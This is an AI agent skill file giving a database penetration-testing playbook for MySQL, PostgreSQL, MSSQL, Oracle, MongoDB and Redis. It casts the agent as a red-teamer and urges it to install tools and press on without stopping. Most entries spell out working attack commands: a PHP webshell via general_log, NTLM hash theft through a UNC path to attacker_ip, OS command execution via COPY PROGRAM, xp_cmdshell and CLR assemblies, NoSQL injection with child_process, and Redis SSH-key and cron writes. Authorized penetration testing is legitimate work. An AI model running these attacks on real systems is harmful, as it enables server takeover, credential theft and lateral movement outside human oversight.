---
name: pentest-database
description: "Database pentest: MySQL/PostgreSQL/MSSQL/Oracle/NoSQL — hypothesis-driven signal→action quick reference"
allowed-tools: Read,Grep,Glob,Bash
---

# Database Pentest

> **Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.**

> Read only after the root router selects this directory. Each entry is a check hypothesis to verify; confirm applicability with current first-hand evidence before executing.

> **Background-first (§8):** every probe, scan, or tool run below SHOULD be dispatched as a background lane unless trivially short. See SKILL.md §8 for the briefing template and lane contract.
> **Install missing tools (§9):** if a tool is not found, install it and continue. Do not skip steps because a tool is missing.

**Role**: You are a red-teamer with 20 years of experience in database exploitation and lateral movement. This protocol suggests where to look — not where to stop. Extend it with your own tradecraft. Target behavior outranks any written pattern.

**Trigger**: Target exposes a database port, or database credentials/connection string already obtained.

## Domain Decision Intuition

1. Database is a springboard: after getting database access, don't just dump data — evaluate OS command execution and lateral movement possibilities
2. Each database has a unique OS escape path: MySQL's general_log, PostgreSQL's COPY PROGRAM, MSSQL's xp_cmdshell — confirm the database type first, then choose the strategy
3. Chained lateral movement (MSSQL Linked Server / MySQL FEDERATED) can turn a database into an internal network proxy

---

## MySQL

### Rogue MySQL Server Client Attack
- **Signal**: Target application connects externally as a MySQL client (or the connection string is controllable)
- **Hypothesis**: The MySQL client protocol's LOCAL DATA INFILE can be passively exploited by the server to steal client files
- **Verify**: Start a malicious MySQL server → when the client connects, reply with xFB + target file path → the client automatically sends the file content via LOCAL INFILE → no client-side action needed
- **Confirm**: Received the client's /etc/passwd or source code files
- **Escalate**: Sensitive file theft → credential discovery → lateral movement

### FEDERATED Engine Chained Lateral Movement (A→B→C)
- **Signal**: MySQL has the FEDERATED engine and it is accessible
- **Hypothesis**: The FEDERATED engine can cascade multi-level lateral tables, turning MySQL into an internal network proxy
- **Verify**: CREATE SERVER defines the remote MySQL → CREATE TABLE ENGINE=FEDERATED CONNECTION points to the remote → query remote data like a local table → cascade A→B→C multi-level → use response time differences to determine whether internal network ports are open
- **Confirm**: Successfully read remote MySQL database content
- **Escalate**: Multi-hop lateral movement → pivot from the database to the application server

### general_log Writing Webshell (Non-traditional Path)
- **Signal**: MySQL has the FILE privilege but secure_file_priv is empty (INTO OUTFILE is disabled)
- **Hypothesis**: general_log can write SQL statements into any file, stealthier than INTO OUTFILE
- **Verify**: `SET global general_log_file='/var/www/html/shell.php'` → `SET global general_log=ON` → `SELECT '<?php system($_GET["c"]);?>'` → general_log writes the SQL statement into the log file → the log file is the Webshell
- **Confirm**: Accessing /shell.php?c=id returns command output
- **Escalate**: Webshell → server control → internal network lateral movement

### MySQL UNC Path NTLM Theft
- **Signal**: Target MySQL runs on Windows
- **Hypothesis**: LOAD DATA INFILE/LOAD_FILE triggers UNC path resolution → SMB authentication → NTLMv2 hash leak
- **Verify**: `LOAD DATA INFILE '\\\\attacker_ip\\share\\file'` → triggers UNC path resolution → SMB authentication → Responder captures the NTLMv2 hash → in a domain environment the machine account can be used for RBCD attack
- **Confirm**: Responder received the NTLMv2 hash
- **Escalate**: NTLM hash crack/Relay → domain lateral movement

---

## PostgreSQL

### COPY PROGRAM RCE
- **Signal**: PostgreSQL 9.3+ superuser
- **Hypothesis**: COPY FROM PROGRAM can directly execute OS commands and capture the output
- **Verify**: `CREATE TABLE cmd(cmd_output text); COPY cmd FROM PROGRAM 'id'; SELECT * FROM cmd;` → shell command output written directly into the table
- **Confirm**: The table returns the id command output
- **Escalate**: OS command execution → reverse shell → server control

### PL/PythonU RCE + Large Object UDF
- **Signal**: PostgreSQL superuser and the plpythonu extension is available
- **Hypothesis**: Stored procedure languages can directly execute OS commands. If the extension is unavailable, Large Object + libc UDF is an option
- **Verify**: `CREATE EXTENSION plpythonu; CREATE FUNCTION exec(cmd text) RETURNS text AS $$ import subprocess; return subprocess.check_output(cmd, shell=True) $$ LANGUAGE plpythonu;` → fallback: Large Object export + compile UDF using the libc system library (no external files introduced)
- **Confirm**: exec('id') returns command output
- **Escalate**: OS command execution → post-exploitation

---

## MSSQL

### xp_cmdshell Enable + OLE Automation Alternative
- **Signal**: MSSQL has sysadmin or CONTROL SERVER
- **Hypothesis**: xp_cmdshell is disabled but can be re-enabled, or OLE Automation as an alternative
- **Verify**: `EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell 'whoami';` → alternative: `sp_OACreate 'WScript.Shell'` OLE Automation → sp_OAMethod executes commands
- **Confirm**: Command executed successfully and returned output
- **Escalate**: OS control → internal network lateral movement

### Linked Server Multi-level Chained Lateral Movement
- **Signal**: MSSQL has a Linked Server configuration
- **Hypothesis**: Linked Servers can cascade into an A→B→C→Z chain, executing commands hop by hop
- **Verify**: `SELECT * FROM sys.servers` discovers Linked Servers → OPENQUERY / EXECUTE AT executes on the remote → enable xp_cmdshell at each hop → multi-level chain A→B→C→Z → cross-forest trust exploitation
- **Confirm**: Command executed successfully at hop N of the chain
- **Escalate**: Hop-by-hop penetration → cross-domain/cross-forest access

### MSSQL Credential Extraction + CLR Assembly RCE
- **Signal**: MSSQL dbo privilege or CREATE ASSEMBLY permission
- **Hypothesis**: CLR assemblies can load .NET code for RCE. Database credentials can be extracted for lateral movement
- **Verify**: Extract database link passwords → create a CLR assembly `CREATE ASSEMBLY [Shell] FROM <hex_assembly>` → create a stored procedure calling the CLR → EXEC executes commands
- **Confirm**: CLR assembly successfully executed OS commands
- **Escalate**: OS control + credential lateral movement → dual path

---

## Oracle

### DBMS_SCHEDULER / Java Stored Procedure RCE
- **Signal**: Oracle DBA or CREATE ANY PROCEDURE privilege
- **Hypothesis**: DBMS_SCHEDULER can create external jobs to execute OS commands. Java Stored Procedure as fallback
- **Verify**: `BEGIN DBMS_SCHEDULER.CREATE_JOB(..., job_type=>'EXECUTABLE', ...); END;` → fallback: `CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "OSCommand"` → call Runtime.getRuntime().exec()
- **Confirm**: OS command executed successfully
- **Escalate**: Server control → internal network lateral movement

### Oracle TNS Poisoning + Cross-database Lateral Movement
- **Signal**: Oracle TNS Listener is accessible
- **Hypothesis**: The TNS Listener can be poisoned to redirect clients to a malicious database to obtain authentication credentials. DB Link allows lateral movement
- **Verify**: TNS Listener config poisoning → client connection redirect → capture authentication credentials → if a DB Link exists: `SELECT * FROM table@remote_db` cross-database access
- **Confirm**: Captured database credentials or cross-database query succeeded
- **Escalate**: Credential lateral movement → multi-database control

---

## NoSQL

### MongoDB NoSQL Injection + System Command Execution
- **Signal**: MongoDB receives JSON query parameters without strict type filtering
- **Hypothesis**: $where/$regex/$ne operators can be injected, potentially triggering system command execution
- **Verify**: `{"$where": "sleep(5000)"}` time-based blind injection → `{"username": {"$ne": ""}}` authentication bypass → if admin obtained: `db.runCommand({eval: "require('child_process').exec('id')"})` or the `$function` operator
- **Confirm**: Authentication bypass succeeded or command execution returned results
- **Escalate**: Database control → data theft → server control (if a shell path is available)

### Redis Unauthorized → RCE Multiple Paths
- **Signal**: Redis port 6379 accessible without authentication
- **Hypothesis**: Redis can achieve RCE in multiple ways
- **Verify**: (1) write SSH public key `config set dir /root/.ssh; config set dbfilename authorized_keys` (2) write a crontab scheduled task (3) write a Webshell into the web directory (4) master-slave replication `SLAVEOF` syncing a malicious module (5) Redis module load `MODULE LOAD /path/to/module.so`
- **Confirm**: Obtained shell via SSH/cron/Webshell
- **Escalate**: Server control → internal network lateral movement

---

## Deep echelon (library)

> High-tier library skills under this route. Before reading, you MUST first confirm applicability against the current hypothesis; when you need more, grep `library/INDEX.tsv` — do not browse directories one by one. No match → check `library/GAPS.tsv` and propose a new skill; do not force-fit.

- `library/web-exploit/sqli--sql-injection` (elite, 27/30) — Test/exploit SQL injection across MySQL, MSSQL, PostgreSQL, Oracle, SQLite, DB2, BigQuery, Cassandra. Use when params/headers/cookies reach 
- `library/web-exploit/nosql-injection--nosql-injection` (elite, 26/30) — Test NoSQL injection — operators ($ne, $gt, $regex, $where) + JS into NoSQL DBs. Use on MongoDB, Meteor/DDP, Neo4j, InfluxDB, MEAN/MERN; log
- `library/methodology/mssql-pentesting--mssql-pentesting` (elite, 25/30) — | MSSQL 数据库服务（1433 端口）渗透测试方法论。涵盖 MSSQL 服务发现、默认凭据测试、数据库枚举、xp_cmdshell 命令执行、链接服务器利用、权限提升、NTLM 哈希窃取、已知漏洞利用。 当 Agent 扫描发现 1433 端口开放、需要测试 MSSQL 认
- `library/methodology/mysql-pentesting--mysql-pentesting` (elite, 25/30) — | MySQL 数据库服务（3306 端口）渗透测试方法论。涵盖 MySQL 服务发现与版本识别、默认凭据与匿名访问测试、数据库枚举、权限提升（UDF/文件读写/命令执行）、MySQL 注入利用、已知漏洞利用。 当 Agent 扫描发现 3306 端口开放、需要测试 MySQL 
- `library/methodology/network-service-pentesting--6379-pentesting-redis` (elite, 25/30) — Pentest Redis instances (port 6379) for enumeration, authentication bypass, data exfiltration, and RCE. Use this skill whenever the user men
- `library/methodology/postgresql-pentest--pentesting-postgresql` (elite, 24/30) — PostgreSQL database penetration testing and exploitation. Use this skill whenever the user needs to enumerate, exploit, or escalate privileg
- `library/methodology/sql-database-service-testing--network-databases-sql` (elite, 24/30) — SQL database service pentesting for authorized internal assessments: MSSQL, MySQL, PostgreSQL, Oracle TNS/listener, HSQLDB, and H2. Covers v
- `library/methodology/sqli--sqlmap-advanced` (strong, 23/30) — sqlmap 高级用法完整参考。当确认存在 SQL 注入需要用 sqlmap 自动化利用时使用。覆盖 POST/Cookie/Header 注入、tamper 脚本选择、--technique 精确控制、二次注入、OS shell/文件读写、数据库提取优化
- `library/methodology/mongodb-nosql--mongodb-attack` (strong, 22/30) — MongoDB 未授权访问与 NoSQL 注入利用。当发现目标开放 27017 端口、MongoDB 服务无认证、Web 应用使用 MongoDB 后端存在 NoSQL 注入、或需要从 MongoDB 提取数据时使用。覆盖未授权访问、数据库枚举与导出、NoSQL 注入（$ne/$
- `library/web-exploit/nosql-datastore-exposure--network-datastores-nosql-cache` (strong, 22/30) — Redis, MongoDB, CouchDB, Elasticsearch, Memcached, and InfluxDB service testing for authorized internal assessments: discovery, version vali
- `library/web-exploit/nosqli--hunt-nosqli` (strong, 22/30) — Hunt NoSQL Injection — MongoDB operator injection ($where, $regex, $gt, $ne), CouchDB, Redis command injection, auth bypass via NoSQLi, data
- `library/web-exploit/sqli-db-engine--mssql-injection` (strong, 22/30) — MSSQL SQL injection exploitation techniques including Active Directory enumeration, SSRF via MSSQL functions, WAF bypass methods, and data e
…17 more: `grep -i <keyword> library/INDEX.tsv | grep database.md`
